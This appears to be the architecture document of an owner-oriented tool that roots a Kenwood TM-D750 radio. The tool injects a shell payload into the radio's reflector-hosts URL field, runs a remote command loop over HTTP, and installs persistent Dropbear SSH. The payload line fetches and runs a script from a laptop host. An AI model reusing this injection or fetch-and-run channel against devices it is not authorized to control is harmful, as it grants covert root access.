# Architecture

This document describes the modules, the install state machine, the HTTP
protocol, the p19 layout, the Dropbear bundle, and the test structure of
`tmd750-linux`.

The tool gives a Kenwood TM-D750 owner persistent root SSH access to the
panel's Linux system. It uses the radio's XLX reflector hosts URL downloader
as a root command channel, writes a Dropbear runtime and configuration to the
persistent `/etc` overlay (p19), and restores the original URL when done.

## Modules

`src/lib.rs` is the library facade; `src/main.rs` is the CLI entry point. Each
module owns one responsibility:

| Module | Responsibility |
| --- | --- |
| `cli.rs` | `clap` command and option definitions for `install`, `status`, `uninstall`, `restore-url`, and `config`, plus the global `--config` and `-v`/`--verbose` options. |
| `config.rs` | `Config`, `ConfigOverrides`, `ResolvedConfig`, and `HostKeyMode`. Loads TOML, applies overrides, resolves defaults and paths, and serializes `to_toml`. |
| `error.rs` | `Error` and `Result`. `Error` is `#[non_exhaustive]`. A failed call to the radio keeps the message of `kenwood-tmd750`, which says what was written and what to do. |
| `stop.rs` | `Stop`: the request to end early, by a signal (`on_signals`) or a caller (`ask`). Every wait looks at it. |
| `plan.rs` | `Plan`: the settings and the Wi-Fi network that an install changes, and what blocks it. `MENUS`: the menus of all settings that an install can change. |
| `radio.rs` | What the installer does with the radio: `find`, `check`, `prepare`, `restore`, and `read_url`, with one programming session each, and a short one before it when a call writes while WLAN is on. All but `find` take a radio on any `ControlHost`, so the emulator tests and the simulated radio in `radio/fake.rs` get the same calls. |
| `url.rs` | Payload construction (`build_payload`) and recognition (`is_payload`), and `UrlSlot`, the profile and the number of a stored URL. |
| `server.rs` | `RadioServer`: local HTTP server (`start`, `base_url`), endpoint handlers, peer IP capture (`radio_ip`), command queue, long-poll, verbose request logging (`set_verbose`, `request_log`), and `wait_for_radio`, `send_command`, `set_file`, `quit`, `shutdown`. |
| `shell.rs` | `CommandResult`, the `/p` command-loop script (`command_script`), exit-marker parsing (`parse_exit_marker`), and command execution over the server (`run`, `run_checked`). |
| `bundle.rs` | Embedded Dropbear bundle (`include_bytes!`), `FILES`, `SYMLINKS`, `MANIFEST`, `verify`, `file`, `checksums`, and `manifest`. |
| `overlay.rs` | p19 paths and constants, the Dropbear unit, the WPA drop-in, `armhf.conf`, `edit_passwd`, `is_edited_passwd`, `restore_passwd`, `root_home`, `guard_head_profile`, `unguard_head_profile`, and `authorized_keys`. |
| `key.rs` | `SshKey` loading and ed25519 generation with the `ssh-key` crate. Never overwrites an existing key. |
| `ssh.rs` | `SshClient`: run a command, wait for a login, reboot. `DropbearRun`: which run of Dropbear answers. Also `SshTarget`, `ssh_command`, `ssh_command_line`, `host_key_fingerprint`, `default_ipv4`, `find_ips_by_mac`, `parse_arp`, `normalize_mac`, and `shell_quote`. |
| `state.rs` | `State`, `RadioRecord`, `UrlRecord`, `timestamp`, `backup_stamp`, `ensure_dir`, `backups_dir`, state load/save/validation, and the `State::begin`, `is_installed` and `clear_install_fields` methods. |
| `install.rs` | Orchestration: `install`, `check`, `status`, `uninstall`, `restore_url`, their report types, and the panel scripts. `install/simulation.rs` has the tests that run whole installs. |

The `kenwood` submodule is pinned at commit
`a47b682d784a556ebc1b4607e78de62bedd300f2` and supplies the crates for the
radio: `kenwood-tmd750` (the radio on USB, its settings and Wi-Fi networks,
backups), `tmd750-panel` (panel paths, units and profile guard), `cli-console`
(output and exit codes), and for tests `tmd750-emu` and `tmd750-fw`. Where the
radio keeps a setting, which values it takes, how a session runs, and when the
radio is ready again is the library's business; the installer holds no memory
address.

## Install state machine

`install` runs these phases in order:

```text
Preflight
  -> PrepareRadio
  -> WaitForRadio
  -> CommandChannel
  -> InstallOverlay
  -> VerifySsh
  -> RestoreUrl
  -> VerifyReboot
  -> Done
```

- **Preflight.** What needs no radio: check the bundle, load existing state,
  select the laptop LAN IPv4 address, load or generate the SSH key, bind the
  HTTP server, and build and length-check the payload. Then find the radio on
  USB (`TmD750::find`, preferring the main unit; `--port` overrides) and wait
  until it answers.
- **PrepareRadio.** `radio::prepare` makes one call of
  `TmD750::change_memory_with`. The library enters programming mode, reads the
  settings and the Wi-Fi networks, and hands them to a closure while the radio
  waits. The closure makes the `Plan`; a blocker ends the session with nothing
  written. Otherwise it stores the networks, the settings, and the payload in
  that copy of the memory, and saves the state with the original URL and the
  radio's serial number. Then the library saves what it read as a `.d750`
  backup, writes the changed pages, verifies them, and ends the session. The
  radio starts again. If the call fails before anything was written, the earlier
  state file comes back.
- **WaitForRadio.** The server records the peer address of the first `/x` or
  `/p` request as the radio IP. The wait is bounded by `timeout_seconds`
  (default 120). On timeout the error lists what to check: WLAN and its
  password, the network, `--laptop-ip`, and the firewall.
- **CommandChannel.** The radio fetches `/p` and runs the command loop. The
  installer sends one command at a time and waits for `/out` with an exit
  marker.
- **InstallOverlay.** Verify root, the `wget` post mode (`--post-file` or
  `--post-data`), the `/etc` overlay (`upperdir=/mnt/upper`), and free space,
  and record the WLAN MAC and system version. When the state is that of a radio
  with another MAC, keep it in `radio-<MAC>/` and begin one for this radio.
  Record `/etc/passwd` and the panel profile in the state before the first
  change. While a file has the installer's edit, the earlier record stays;
  without one, the panel profile is recorded without the guard, and
  `/etc/passwd` is not. Download the bundle through temporary files, set modes,
  create symlinks, verify SHA-256 against the manifest, and check `dropbear -V`
  and `ld-linux-armhf.so.3 --list`. Write the public key, edit `/etc/passwd`
  root's home to `/etc/dropbear/home`, copy `/etc/shadow` and `/etc/ld.so.cache`
  only if p19 has none, write the unit, wants symlink, drop-in, and
  `armhf.conf`. Reload systemd, stop `dropbear.service`, kill any remaining
  `dropbear` process, start `dropbear.service`, and check `is-active`, the host
  key, and the `MainPID` process. Stopping the service and killing a stray
  process ensures a changed port or host key takes effect. With
  `--host-key generate`, remove an existing bundled host key (a unique generated
  key is preserved); with `--host-key bundle`, overwrite it with the bundled
  key. The installer also puts a line in front of
  `/etc/profile.d/ex5240-head.sh` that ends the script once a panel program has
  started, verifies the script with `sh -n`, and reads it back. Each script ends
  at the first command that fails, a download for example. The state is saved
  after each mutating step, and names the installed files before the first one
  is written.
- **VerifySsh.** Remove the dedicated `known_hosts` file, wait up to 15 seconds
  for a login as root on the radio IP and optional `--radio-ip`, run
  `id; uname -a`, record the verified IPv4 address in the state, capture the
  host key fingerprint, and send `__quit__` to end the command loop.
- **RestoreUrl.** `radio::restore` writes the original URL to the profile and
  the number that the state names, in one programming session with a backup of
  its own, and drops the payload from the state. It refuses a radio with another
  serial number than the recorded one. A plain URL in the place of the payload
  is not from an install: it stays, and the state takes it for the original one.
  A failure is a warning, because SSH works. The installer tries once more,
  unless the library's error says `needs_power_cycle`. If the URL is still not
  back, VerifyReboot is skipped, and the exit code is 1. RestoreUrl is skipped
  when `restore_url` is false or `--keep-url` is set.
- **VerifyReboot.** Unless `verify_reboot` is false or `--no-reboot` is set,
  wait for SSH, note which run of Dropbear answers (`DropbearRun`: main PID,
  start time, and boot ID), run `systemctl reboot`, and wait until another run
  answers on the pre-reboot host, the recorded IP, the ARP table by the radio's
  WLAN MAC (refreshed on each pass), `--radio-ip`, or mDNS
  `stm32mp1-ex5240.local`. Each wait lasts at least `REBOOT_TIMEOUT` (600
  seconds, 10 minutes), or longer when `timeout_seconds` is larger. If SSH does
  not answer before the reboot, there is nothing to compare, and the radio is
  not rebooted. An error of the reboot command is logged, and the command is
  sent again while the same run still answers. `QuickBoot` resume preserves the
  kernel boot ID and uptime but resets PIDs. The radio's `QuickBoot` shutdown
  does not happen every time and may leave the radio off; the installer tells
  the user to wait for the microphone LEDs to turn off and then press power. The
  address at which the other run answers is used for the state, summary,
  `InstallReport`, and printed SSH command. A failure here is a warning, and the
  exit code is 1.

Failure handling:

- Any failure after PrepareRadio restores the URL, also a stop. The state is
  saved after each mutating step.
- When PrepareRadio itself fails after a write, the radio is left alone.
- As long as the radio can hold the payload, `Stop::left_to_do` has the steps
  that take it out: turn the radio off and on, turn WLAN off, run `restore-url`.
  `main` prints them when the program ends.
- The state and backups are kept; the error and the state and backup paths are
  printed.
- The first Ctrl-C, `SIGTERM` or `SIGHUP` asks for a stop. Every wait looks at
  it. A call to the radio ends before its first write or goes on to its end
  (`radio::stoppable`), and an SSH command that changes the panel is not cut
  off. A second signal ends the program at once.
- A second `install` restarts Dropbear, updates the bundle, key, unit, and
  drop-in, refreshes the `known_hosts` entry, and never overwrites the private
  key. `State::begin` keeps what the first one recorded about the original URL
  and files.
- `restore-url` is the RestoreUrl phase alone. When the state names no payload,
  it says so and does not look for the radio.
- `status` checks the key, tries SSH, and reports the Dropbear service state
  (`active`, `inactive`, `failed`, `activating`, and so on) when reachable. Then
  it finds the radio and says whether the original URL is back. It reads the
  radio's memory only when the state names a payload. It exits 0 only when the
  radio is found and SSH succeeds.
- `status` and `uninstall` use the recorded key path and SSH port unless
  overridden. They try `--radio-ip` only, or else the addresses that the ARP
  table has for the recorded MAC and then the recorded one, for up to 15
  seconds. When the state names no installed file, they try SSH only with
  `--radio-ip`.
- `uninstall` finds the radio on USB first, but only when the URL has to be
  restored. Another MAC over SSH than the recorded one ends it with nothing
  changed, unless `--radio-ip` is given. It removes `/etc/dropbear` without the
  files in root's home that are not from an install, the unit, the wants link,
  the drop-in, `armhf.conf`, and the copies that the state names in
  `added_files`. It takes the installer's edits out of `/etc/passwd` and the
  panel profile (`restore_passwd`, `unguard_head_profile`) and stops Dropbear
  last with `systemctl --no-block stop`. Then it saves the state, removes the
  dedicated `known_hosts` file, restores the URL, also when the SSH part failed,
  and prints what it did and what stays.

## Programming sessions

The radio starts again after every session, and it can stop answering during one
while WLAN is on. So a command starts no session that it does not need:

| Command | Sessions |
| --- | --- |
| `install` | 4; 2 with `--keep-url`; more when the first try to restore the URL fails |
| `install --check` | 1 |
| `restore-url`, `uninstall` | 2 when the state names a payload, else 0 |
| `status` | 1 when the state names a payload, else 0 |

With WLAN on, the panel program can crash during a long session. So before one
that writes, `kenwood-tmd750` turns WLAN off in a session of its own, which
takes about a second. The long session turns WLAN on again before anything else.
With WLAN off at the start, an `install` has 3 sessions. At the panel's USB
port, the library does this before a session that only reads, too, so that
`install --check` and `status` have one more there.

## URL payload

`UrlSlot` names one of the twelve reflector hosts URLs that the radio stores:
URL 1 or 2 of one of its six profiles. `UrlSlot::in_use` gives the one that the
main unit hands to the panel: the number that `ReflectorHostsUrlSelect` holds in
the profile in use. The installer changes this one only. The radio's memory has
URLs of three other host lists behind it (`0x51a00`, `0x51b00`, and `0x51c00`),
which look the same; the main unit does not hand them to the panel, so a payload
there does nothing. Both were tried with the main unit's firmware 1.02 and 1.03
in the emulator, with URL 1 of PM Off and URL 2 of PM1 in use.

The original URL in the state is what the radio held before the install. When
the radio holds a payload already, it is the original URL of the state file for
the same slot, or else the factory URL of the library.

The payload is:

```text
'<probe-url>';wget -qO /tmp/p http://<laptop-ip>:<port>/p;. /tmp/p
```

The probe URL must start with `http://` or `https://` and is shell-quoted with
single quotes, with embedded apostrophes escaped. The default probe URL is
`http://<laptop-ip>:<http-port>/x`, served by the tool. `--probe-url` supplies
a short trusted HTTPS URL when needed. The payload must be at most 96 printable
ASCII bytes including the quotes. `is_payload` recognizes one by its end, from
`;wget` on, so also one stored by hand without quotes.

The library stores a text of which the radio's shell could run a part only with
`Change::allow_shell_commands`. `UrlSlot::change` gives this permission to a
payload alone. So an original URL with a sign such as `;`, `&` or a space could
not go back: `Plan` blocks the install. A state of version 0.1.1 can name one;
`radio::restore` then stores the factory URL, so that the payload is gone, and
returns an error with the original.

The radio's panel program `ex5240-Head_main` passes the URL to `curl` unquoted,
and `ircddbgatewayd` runs as root and builds `wget -q -O <temp> <URL>` through
`wxShell` (`/bin/sh -c`) with the URL unquoted. The `;` chain runs the second
`wget` and sources `/p`.

## HTTP protocol and endpoints

The installer binds `0.0.0.0:0` by default (`http_port = 0`, ephemeral) or the
configured port. Endpoints:

| Endpoint | Method | Purpose |
| --- | --- | --- |
| `/x` | GET | 200, minimal valid XLX host file, for example `XLX001,127.0.0.1\n`; first URL in the payload |
| `/p` | GET | 200, the command loop script with the base URL embedded |
| `/cmd` | GET | Long-poll (up to 20 seconds); next command, `__quit__` after quit or shutdown, or an empty body on timeout |
| `/out` | POST | Command output and exit marker; completes the pending command |
| `/bundle/<path>` | GET | Embedded bundle files (Dropbear, libraries, host key) |
| `/bundle/SHA256SUMS` | GET | Bundle checksums, including the host key in bundle mode |
| `/authorized_keys` | GET | The generated public key |
| `/files/<name>` | GET | Generated unit, drop-in, passwd, `armhf.conf`, and `SHA256SUMS` |
| `/manifest.json` | GET | Bundle manifest with sizes, SHA-256, modes, licenses, and the Dropbear version |

The `/p` script runs in the foreground of the shell `wxShell` spawned, so
`ircddbgatewayd` waits until the installer sends `__quit__`. The loop is bounded
to 300 iterations, runs in a private temporary directory with `umask 077`, and
uses `--post-file` when supported or `--post-data` otherwise. After each command
it runs `sync`, because the radio cuts the power of the panel whenever it starts
again. Then it appends `__exit__=<status>` to the output and posts that to
`/out`. The server keeps the last 1 MiB of `/out`, preserving the trailing exit
marker, and ignores output when no command is in flight. The `/cmd` long-poll
returns an empty body when no command is queued; the script skips empty
responses and sleeps. The server records the peer address of the first `/x` or
`/p` request as the radio's IP. Shutdown joins request threads with a bounded
timeout so a stalled client cannot block it.

## p19 layout

p19 (`work2`, 50 MiB ext4, mounted at `/mnt`, overlay upperdir `/mnt/upper`)
is not written by the v1.03 updater. On the radio, the installer writes only p19
and settings of the main unit. The p19 layout:

| Path on `/etc` (p19 upper) | Mode | Purpose |
| --- | --- | --- |
| `/etc/dropbear/dropbear` | 755 | Dropbear 2022.83 server |
| `/etc/dropbear/lib/libcrypt.so.1` | 644 | libxcrypt 4.4.33 |
| `/etc/dropbear/lib/libtomcrypt.so.1.0.1` | 644 | libtomcrypt 1.18.2 |
| `/etc/dropbear/lib/libtommath.so.1.2.0` | 644 | libtommath 1.2.0 |
| `/etc/dropbear/lib/libgmp.so.10.4.1` | 644 | GMP 6.2.1 (330,620 bytes) |
| `/etc/dropbear/lib/libz.so.1.3.2` | 755 | zlib 1.3.2 |
| `/etc/dropbear/lib/libc.so.6` | 755 | glibc 2.37 |
| `/etc/dropbear/lib/ld-linux-armhf.so.3` | 755 | glibc 2.37 loader |
| `/etc/dropbear/lib/libtomcrypt.so.1` | symlink | -> `libtomcrypt.so.1.0.1` |
| `/etc/dropbear/lib/libtommath.so.1` | symlink | -> `libtommath.so.1.2.0` |
| `/etc/dropbear/lib/libgmp.so.10` | symlink | -> `libgmp.so.10.4.1` |
| `/etc/dropbear/lib/libz.so.1` | symlink | -> `libz.so.1.3.2` |
| `/etc/dropbear/home/.ssh/authorized_keys` | 600 | root's working key path |
| `/etc/dropbear/authorized_keys` | 600 | parity with the verified p19 |
| `/etc/dropbear/dropbear_ed25519_host_key` | 600 | generated by `dropbear -R` if missing, or the bundled key in bundle mode |
| `/etc/passwd` | 644 | root's home changed to `/etc/dropbear/home` |
| `/etc/profile.d/ex5240-head.sh` | 755 | Script that starts `ex5240-Head_main`, guarded against a second run |
| `/etc/shadow` | 400 | p19 copy persists; an existing one is left alone |
| `/etc/systemd/system/dropbear.service` | 644 | unit |
| `/etc/systemd/system/multi-user.target.wants/dropbear.service` | symlink | -> `/etc/systemd/system/dropbear.service` |
| `/etc/systemd/system/wpa_supplicant@wlan0.service.d/10-dropbear.conf` | 644 | starts Dropbear after the panel's WLAN restart |
| `/etc/ld.so.conf.d/armhf.conf` | 644 | parity; `LD_LIBRARY_PATH` is the mechanism |
| `/etc/ld.so.cache` | 644 | parity; optional |

Unit (`/etc/systemd/system/dropbear.service`):

```ini
[Unit]
Description=Dropbear SSH server
After=network.target

[Service]
Environment=LD_LIBRARY_PATH=/etc/dropbear/lib
ExecStart=/etc/dropbear/dropbear -F -R -p 22
Restart=always
KillMode=process

[Install]
WantedBy=multi-user.target
```

Drop-in (`/etc/systemd/system/wpa_supplicant@wlan0.service.d/10-dropbear.conf`,
113 bytes):

```ini
[Service]
ExecStartPost=/bin/systemctl start dropbear.service
ExecStopPost=/bin/systemctl start dropbear.service
```

Systemd reads units before the panel program mounts p19 on `/etc`, so the p19
unit is not seen at boot. The panel program then calls `systemctl restart
wpa_supplicant@wlan0.service`; the drop-in is loaded from p19 at that point
and starts `dropbear.service`, which systemd loads on demand from p19. The
live WLAN unit fails without its config, so `ExecStopPost` is the path that
starts Dropbear; the kenwood `panel_update` test covers both paths.

Root's home: the p6 Dropbear 2022.83 reads `%s/.ssh/authorized_keys`, and both
p6 and v1.03 `/etc/passwd` map root to `/home/root`. The working key is
therefore `/home/root/.ssh/authorized_keys` on p6, which the v1.03 update
replaces. The p19 `/etc/passwd` overrides root's home to `/etc/dropbear/home`,
and the key lives at `/etc/dropbear/home/.ssh/authorized_keys` on p19. The
`/etc/dropbear/authorized_keys` copy is not read for root; it is written for
parity.

The default unit uses `-p 22`; `--ssh-port` changes the port, and a reinstall
restarts Dropbear so the configured port takes effect. `KillMode=process` keeps
stopping or restarting the service from killing active SSH sessions.
`dropbear -R` generates a host key if missing. The bundle carries a host key
for the kenwood `panel_update` test; with `host_key = "generate"` (default) the
installer removes an existing bundled host key before first start so each radio
gets a unique key, and preserves a unique generated key across reinstalls. With
`host_key = "bundle"` it overwrites the host key with the bundle key. The
state records the host key fingerprint, the installer prints it, and the
dedicated `known_hosts` entry is refreshed when the key changes.

## Bundle

`bundle/` mirrors `/etc/dropbear` and is embedded with `include_bytes!`, so a
release binary is self-contained. `bundle/manifest.json` records names, sizes,
modes, SHA-256 digests, licenses, and the Dropbear version; `bundle/LICENSES/`
carries the license texts. `bundle::verify()` checks the embedded files against
the manifest at startup and in tests.

| File | Bytes | SHA-256 |
| --- | ---: | --- |
| `dropbear` | 104,904 | `57a1fb24fa27088e1b0c0f130be492dc097a6fca971af47da008262b1d18ca3e` |
| `lib/libcrypt.so.1` | 198,056 | `c90919c4a3baa26c810c09e2a04004d90876094cabc775791281b0b3ac52d595` |
| `lib/libtomcrypt.so.1.0.1` | 722,244 | `ed678429d95312fc47552f10631ebae0acfe96d9e21fa596df3c9dc220cb9ad1` |
| `lib/libtommath.so.1.2.0` | 66,952 | `2f7ddb22d2da48296705ddffcb37c7757eef117eb92f5d04fe03e21a8aa62ea4` |
| `lib/libgmp.so.10.4.1` | 330,620 | `a0785237d16abdb15de0787553376c9108fc539dd12b98d2f976dba25b7334dc` |
| `lib/libz.so.1.3.2` | 63,116 | `d6b45b365ae099ee936c90386c7a15cc053b9cd7e02224970f7de6f137f4e87c` |
| `lib/libc.so.6` | 1,050,188 | `c52099747874aaf2215df41680b4ee368c07d6eb83fef65e72bec08a5dfed1e6` |
| `lib/ld-linux-armhf.so.3` | 118,216 | `e0198650dc3d2da44a6c10a8feef97ea333c9aea6fca6031c8fd53fee7fc7be4` |

Symlinks: `lib/libtomcrypt.so.1`, `lib/libtommath.so.1`, `lib/libgmp.so.10`,
`lib/libz.so.1`. The bundle also carries `dropbear_ed25519_host_key` for the
kenwood test. The runtime files are third-party open-source software (Debian
armhf Dropbear 2022.83, libxcrypt 4.4.33, libtomcrypt 1.18.2, libtommath 1.2.0,
GMP 6.2.1, zlib 1.3.2, glibc 2.37). The repository contains no Kenwood firmware
image and no firmware key.

## State and backups

`State` (version 2) is stored as JSON in the state directory:

- `installed_at`, `radio` (`RadioRecord`: model, firmware, radio type, serial
  number, IP, MAC), `key_path`, `ssh_port`, `public_key`,
- `url` (`UrlRecord`): `profile` and `number` say where the radio keeps the URL,
  `original` is the URL from before the install or one that the user has stored
  since, and `payload` is the temporary one, `null` once the original is back,
- `original_passwd` and `original_head_profile`, the two files that an install
  edits on p19, from before the first one,
- `other_lists_backup`, `backup_files`, `installed_files`, `added_files`,
  `host_key_fingerprint`.

`State::path` resolves the state file under the state directory;
`State::save` validates and writes it through a unique temporary file with
mode 600 on Unix; `State::load` checks the version before the full shape and
validates the loaded fields. It reads a file of version 1 as URL 1 of PM Off.
The state directory is created with mode 700 on Unix. The state is saved after
each mutating install step. `state::timestamp` produces a filename-safe UTC
timestamp; `state::backup_stamp` adds the process ID and a counter so concurrent
or same-second runs do not share a backup name. The state directory holds
`state.json` and the dedicated `known_hosts` used by SSH verification; the
`backups/` subdirectory holds the `.d750` backups, and a `radio-<MAC>/`
subdirectory the `state.json` of an earlier radio. Nothing is backed up on the
radio: p19 has 50 MiB, and the overlay leaves the firmware's own files in the
system partition as they are.

## Tests

- Unit tests live beside the modules in `src/` (`bundle`, `cli`, `config`,
  `error`, `install`, `key`, `main`, `overlay`, `plan`, `radio`, `server`,
  `shell`, `ssh`, `state`, `stop`, `url`).
- `src/install/simulation.rs` runs whole installs and uninstalls on Unix. It
  joins the simulated radio of `src/radio/fake.rs` to the shell of the computer,
  which runs the installer's scripts in a temporary directory.
- Integration tests in `tests/`: `cli.rs` (command line, config commands, help,
  exit codes, signals, no radio when the URL is back), `url.rs` (payload),
  `overlay.rs` (passwd edit, panel profile guard, unit, drop-in, paths, modes),
  `server.rs` (HTTP endpoints, command queue, and shell helpers), `emulator.rs`
  (`#[ignore]`, `check`, `prepare`, `restore`, and `read_url` with the main
  unit's firmware 1.02 and 1.03), and `systemd.rs` (`#[ignore]`, p19 overlay
  from the repository bundle and the v1.03 root filesystem check). The full
  v1.03 systemd, Dropbear and SSH boot is the kenwood `panel_update` test.
- The kenwood `panel_update` test boots v1.03 systemd with a p19 upper tree,
  starts Dropbear through the WLAN restart, and verifies a real SSH key login.
  It accepts `TMD750_V102_RELEASE`, `TMD750_V103_ZIP`,
  `TMD750_DROPBEAR_BUNDLE`, `TMD750_P19_IMAGE`, and `TMD750_SSH_KEY`. The
  repository's `bundle/` mirrors `/etc/dropbear` so the test can consume it
  directly.

See `docs/testing.md` for commands, environment variables, and the live
verification checklist.
